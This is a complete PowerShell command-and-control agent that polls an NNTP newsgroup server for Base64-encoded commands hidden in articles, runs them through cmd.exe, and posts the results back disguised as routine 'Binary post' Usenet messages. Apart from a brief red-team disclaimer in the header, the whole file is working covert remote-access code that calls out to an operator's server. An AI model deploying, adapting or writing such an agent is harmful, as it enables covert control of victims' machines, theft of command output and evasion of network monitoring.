<#
.SYNOPSIS
    nntpsh-agent.ps1 - NNTP-based C2 Agent (PowerShell)

.DESCRIPTION
    Connects to an NNTP C2 server, retrieves commands from article bodies,
    executes them via cmd.exe, and posts output back as new articles.
    All C2 data is Base64-encoded within RFC 977-compliant article bodies.

    For authorized penetration testing and educational use only.

.PARAMETER ServerIP
    IP address of the C2 NNTP server (required).

.PARAMETER PollInterval
    Seconds between check-ins (default: 5).

.PARAMETER Port
    NNTP server port (default: 119).

.PARAMETER C2Group
    C2 newsgroup name (default: alt.binaries.misc).

.PARAMETER Debug
    Enable debug output for troubleshooting.

.EXAMPLE
    .\nntpsh-agent.ps1 -ServerIP 192.168.1.100
    .\nntpsh-agent.ps1 -ServerIP 192.168.1.100 -PollInterval 10 -Port 119
#>

param(
    [Parameter(Mandatory=$false)]
    [string]$ServerIP = "",

    [Parameter(Mandatory=$false)]
    [int]$PollInterval = 5,

    [Parameter(Mandatory=$false)]
    [int]$Port = 119,

    [Parameter(Mandatory=$false)]
    [string]$C2Group = "alt.binaries.misc",

    [Parameter(Mandatory=$false)]
    [switch]$DebugMode
)

$Script:DebugEnabled = $DebugMode

function Write-Debug-Log {
    param([string]$Message)
    if ($Script:DebugEnabled) {
        Write-Host "[DEBUG] $Message" -ForegroundColor Yellow
    }
}

# Show help if no server IP provided
if ([string]::IsNullOrEmpty($ServerIP)) {
    Write-Host "Usage: .\nntpsh-agent.ps1 -ServerIP <server_ip> [-PollInterval <seconds>] [-Port <port>] [-C2Group <group>] [-DebugMode]"
    Write-Host "  -ServerIP      IP address of the C2 NNTP server (required)"
    Write-Host "  -PollInterval  Seconds between check-ins (default: 5)"
    Write-Host "  -Port          NNTP server port (default: 119)"
    Write-Host "  -C2Group       C2 newsgroup name (default: alt.binaries.misc)"
    Write-Host "  -DebugMode     Enable debug output for troubleshooting"
    exit 1
}

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

$Script:SocketTimeout = 15000   # milliseconds
$Script:CommandTimeout = 30     # seconds
$Script:C2From = "sys-notify@binaries.example.net (System Notifier)"
$Script:C2SubjectPrefix = "Binary post"
$Script:C2ServerName = "news.localnet.example"
$Script:ShutdownRequested = $false
$Script:CurrentClient = $null


# ---------------------------------------------------------------------------
# NNTP Communication
# ---------------------------------------------------------------------------

function Connect-NntpServer {
    param(
        [string]$Server,
        [int]$Port
    )

    $client = New-Object System.Net.Sockets.TcpClient
    $client.ReceiveTimeout = $Script:SocketTimeout
    $client.SendTimeout = $Script:SocketTimeout
    $client.Connect($Server, $Port)

    $stream = $client.GetStream()
    # Use UTF8 encoding without BOM to avoid sending \uFEFF prefix
    $utf8NoBom = New-Object System.Text.UTF8Encoding $false
    $reader = New-Object System.IO.StreamReader($stream, $utf8NoBom)
    $writer = New-Object System.IO.StreamWriter($stream, $utf8NoBom)
    $writer.AutoFlush = $true

    # Read greeting
    $greeting = $reader.ReadLine()
    if (-not $greeting) {
        $client.Close()
        throw "No greeting received from server"
    }

    Write-Debug-Log "RECV: $greeting"

    $code = 0
    if ($greeting.Length -ge 3) {
        [int]::TryParse($greeting.Substring(0, 3), [ref]$code) | Out-Null
    }

    if ($code -ne 200 -and $code -ne 201) {
        $client.Close()
        throw "Bad greeting: $greeting"
    }

    return @{
        Client = $client
        Reader = $reader
        Writer = $writer
    }
}


function Send-NntpCommand {
    param(
        [System.IO.StreamWriter]$Writer,
        [string]$Command
    )

    Write-Debug-Log "SEND: $Command"
    $Writer.Write($Command + "`r`n")
}


function Read-NntpResponse {
    param(
        [System.IO.StreamReader]$Reader
    )

    $line = $Reader.ReadLine()
    if ($null -eq $line) {
        throw "Connection closed by server"
    }

    Write-Debug-Log "RECV: $line"

    $code = 0
    if ($line.Length -ge 3) {
        [int]::TryParse($line.Substring(0, 3), [ref]$code) | Out-Null
    }

    return @{
        Code = $code
        Line = $line
    }
}


function Read-MultilineResponse {
    param(
        [System.IO.StreamReader]$Reader
    )

    $lines = @()
    while ($true) {
        $line = $Reader.ReadLine()
        if ($null -eq $line) {
            break
        }
        if ($line -eq ".") {
            break
        }
        # Dot-unstuffing
        if ($line.StartsWith("..")) {
            $line = $line.Substring(1)
        }
        $lines += $line
    }

    return $lines
}


# ---------------------------------------------------------------------------
# Article Helpers
# ---------------------------------------------------------------------------

function New-MessageId {
    $timestamp = [int][double]::Parse(
        (Get-Date -UFormat %s))
    $rand = -join ((97..122) + (48..57) | Get-Random -Count 8 |
        ForEach-Object { [char]$_ })
    return "<$timestamp.$rand@$($Script:C2ServerName)>"
}


function Get-FormattedDate {
    return (Get-Date).ToUniversalTime().ToString(
        "ddd, dd MMM yyyy HH:mm:ss +0000",
        [System.Globalization.CultureInfo]::InvariantCulture)
}


function ConvertTo-DotStuffed {
    param([string]$Line)
    if ($Line.StartsWith(".")) {
        return "." + $Line
    }
    return $Line
}


# ---------------------------------------------------------------------------
# C2 Operations
# ---------------------------------------------------------------------------

function Get-C2Command {
    param(
        [System.IO.StreamWriter]$Writer,
        [System.IO.StreamReader]$Reader,
        [string]$Newsgroup
    )

    # GROUP
    Send-NntpCommand -Writer $Writer -Command "GROUP $Newsgroup"
    $resp = Read-NntpResponse -Reader $Reader
    if ($resp.Code -ne 211) {
        return ""
    }

    # Parse high water mark from "211 count first last groupname"
    $parts = $resp.Line -split '\s+'
    if ($parts.Count -lt 4) {
        return ""
    }
    $highWater = $parts[3]

    # ARTICLE
    Send-NntpCommand -Writer $Writer -Command "ARTICLE $highWater"
    $resp = Read-NntpResponse -Reader $Reader
    if ($resp.Code -ne 220) {
        return ""
    }

    # Read article
    $articleLines = Read-MultilineResponse -Reader $Reader

    # Find body after blank line
    $bodyStart = 0
    for ($i = 0; $i -lt $articleLines.Count; $i++) {
        if ([string]::IsNullOrWhiteSpace($articleLines[$i])) {
            $bodyStart = $i + 1
            break
        }
    }

    if ($bodyStart -ge $articleLines.Count) {
        return ""
    }

    $bodyText = ($articleLines[$bodyStart..($articleLines.Count - 1)] -join "`n").Trim()
    if ([string]::IsNullOrEmpty($bodyText)) {
        return ""
    }

    # Base64 decode
    try {
        $decoded = [System.Text.Encoding]::UTF8.GetString(
            [System.Convert]::FromBase64String($bodyText))
    }
    catch {
        return ""
    }

    if ($decoded -eq "NOOP") {
        return ""
    }

    return $decoded
}


function Send-C2Output {
    param(
        [System.IO.StreamWriter]$Writer,
        [System.IO.StreamReader]$Reader,
        [string]$Newsgroup,
        [string]$Output
    )

    # POST
    Send-NntpCommand -Writer $Writer -Command "POST"
    $resp = Read-NntpResponse -Reader $Reader
    if ($resp.Code -ne 340) {
        return $false
    }

    # Encode output
    $b64 = [System.Convert]::ToBase64String(
        [System.Text.Encoding]::UTF8.GetBytes($Output))

    # Build article
    $msgId = New-MessageId
    $date = Get-FormattedDate
    $randNum = Get-Random -Minimum 1000 -Maximum 9999

    # Send headers
    Send-NntpCommand -Writer $Writer -Command "From: $($Script:C2From)"
    Send-NntpCommand -Writer $Writer -Command "Newsgroups: $Newsgroup"
    Send-NntpCommand -Writer $Writer -Command "Subject: $($Script:C2SubjectPrefix) #$randNum - segment 1"
    Send-NntpCommand -Writer $Writer -Command "Date: $date"
    Send-NntpCommand -Writer $Writer -Command "Message-ID: $msgId"

    # Blank line
    Send-NntpCommand -Writer $Writer -Command ""

    # Send Base64 body in 76-char chunks
    for ($i = 0; $i -lt $b64.Length; $i += 76) {
        $chunkLen = [Math]::Min(76, $b64.Length - $i)
        $chunk = $b64.Substring($i, $chunkLen)
        Send-NntpCommand -Writer $Writer -Command (ConvertTo-DotStuffed $chunk)
    }

    # Terminator
    Send-NntpCommand -Writer $Writer -Command "."

    # Read response
    $resp = Read-NntpResponse -Reader $Reader
    return ($resp.Code -eq 240)
}


# ---------------------------------------------------------------------------
# Command Execution
# ---------------------------------------------------------------------------

function Invoke-ShellCommand {
    param([string]$Cmd)

    try {
        $output = cmd.exe /c $Cmd 2>&1 | Out-String
        if ([string]::IsNullOrWhiteSpace($output)) {
            $output = "(no output)`n"
        }
        return $output
    }
    catch {
        return "(error: $($_.Exception.Message))`n"
    }
}


# ---------------------------------------------------------------------------
# Main Loop
# ---------------------------------------------------------------------------

Write-Host "[*] nntpsh agent starting"
Write-Host "[*] Server: ${ServerIP}:${ServerPort}"
Write-Host "[*] C2 group: $C2Group"
Write-Host "[*] Poll interval: ${PollInterval}s"
Write-Host "[*] Press Ctrl+C to exit"
Write-Host "[*] Polling...`n"

$outputBuffer = ""

# Register Ctrl+C handler
[Console]::TreatControlCAsInput = $false
$null = Register-EngineEvent -SourceIdentifier PowerShell.Exiting -Action {
    $Script:ShutdownRequested = $true
}

try {
    while (-not $Script:ShutdownRequested) {
        try {
            # Connect
            $conn = Connect-NntpServer -Server $ServerIP -Port $Port
            $writer = $conn.Writer
            $reader = $conn.Reader
            $client = $conn.Client
            $Script:CurrentClient = $client

            # Phase 1: POST output from previous command if any
            if ($outputBuffer -and $outputBuffer.Length -gt 0) {
                $success = Send-C2Output -Writer $writer -Reader $reader `
                                         -Newsgroup $C2Group -Output $outputBuffer
                if ($success) {
                    Write-Host "[>] Output posted ($($outputBuffer.Length) bytes)"
                    $outputBuffer = ""
                }
                else {
                    Write-Host "[!] Failed to post output"
                }
            }

            # Phase 2: Retrieve command
            $command = Get-C2Command -Writer $writer -Reader $reader `
                                     -Newsgroup $C2Group

            if ($command -and $command.Length -gt 0) {
                Write-Host "[<] Received: $command"
                $output = Invoke-ShellCommand -Cmd $command
                $outputBuffer = $output
                Write-Host "[>] Output buffered ($($outputBuffer.Length) bytes)"
            }

            # QUIT
            try {
                Send-NntpCommand -Writer $writer -Command "QUIT"
                $null = Read-NntpResponse -Reader $reader
            }
            catch {
                # Ignore quit errors
            }

            $client.Close()
            $Script:CurrentClient = $null
        }
        catch {
            if (-not $Script:ShutdownRequested) {
                Write-Host "[!] Error: $($_.Exception.Message)"
            }
        }

        if ($Script:ShutdownRequested) {
            break
        }

        # Use shorter sleep intervals to allow faster shutdown response
        for ($i = 0; $i -lt ($PollInterval * 10); $i++) {
            if ($Script:ShutdownRequested) {
                break
            }
            Start-Sleep -Milliseconds 100
        }
    }
}
finally {
    # Cleanup on exit
    Write-Host "`n[*] Shutting down..."
    if ($Script:CurrentClient -and $Script:CurrentClient.Connected) {
        try {
            $Script:CurrentClient.Close()
        }
        catch {
            # Ignore cleanup errors
        }
    }
    Write-Host "[*] Agent shutdown complete."
}
